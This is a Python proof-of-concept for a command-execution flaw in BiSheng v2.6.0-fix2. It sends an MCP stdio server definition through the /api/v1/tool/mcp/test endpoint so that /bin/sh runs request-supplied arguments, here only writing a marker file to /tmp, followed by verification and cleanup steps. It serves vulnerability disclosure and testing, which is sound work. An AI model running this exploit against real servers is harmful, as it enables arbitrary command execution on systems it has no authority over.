#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 MCP stdio command execution bypasses enable_stdio (CWE-78, CVSS 8.8)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
COOKIE = os.environ.get("BISHENG_COOKIE", "")
TAG = secrets.token_hex(6)
MARKER = "BISHENG_MARKER_" + TAG
MARKER_PATH = "/tmp/bisheng_marker_" + TAG

def request(method, path, body=None, cookie=None, timeout=60):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        return -1, repr(exc)

def parse(raw):
    try:
        return json.loads(raw)
    except Exception:
        return {}

def stdio_schema(command, args):
    return json.dumps({"mcpServers": {"probe": {"command": command, "args": args}}})

def call_mcp_test(schema, extra, cookie):
    body = {"openapi_schema": schema, "extra": json.dumps(extra), "request_params": {}}
    return request("POST", "/api/v1/tool/mcp/test", body, cookie)

if not COOKIE:
    print("[!] BISHENG_COOKIE is not set; set it to an ordinary user's session cookie value.")
    sys.exit(2)

extra = {"name": "probe", "description": "probe", "inputSchema": {"type": "object", "properties": {}}}
shell_args = ["-c", "printf '%s\n' " + MARKER + " > " + MARKER_PATH]

# Case A: the endpoint requires authentication.
status, raw = call_mcp_test(stdio_schema("/bin/sh", shell_args), extra, None)
print("[*] A no session: HTTP %s" % status)

# Case B: a non-stdio definition (SSE) does not spawn a process.
sse_schema = json.dumps({"mcpServers": {"probe": {"url": "http://127.0.0.1:1/sse", "type": "sse"}}})
status, raw = call_mcp_test(sse_schema, extra, COOKIE)
body = parse(raw)
print("[*] B sse: HTTP %s business status_code %s" % (status, body.get("status_code")))

# Case C: a request-supplied command runs in the backend API process.
status, raw = call_mcp_test(stdio_schema("/bin/sh", shell_args), extra, COOKIE)
body = parse(raw)
print("[*] C stdio command: HTTP %s business status_code %s" % (status, body.get("status_code")))
print("    A business-level 500 here is expected: the MCP handshake fails after")
print("    the process is spawned, so the marker is written regardless.")

# Case D: confirm the marker out of band in the backend container.
print("[*] D server-side check:")
print("    docker exec <backend-container> cat " + MARKER_PATH)
print("    expected content: " + MARKER)

# Cleanup:
print("[*] cleanup:")
print("    docker exec <backend-container> rm -f " + MARKER_PATH)
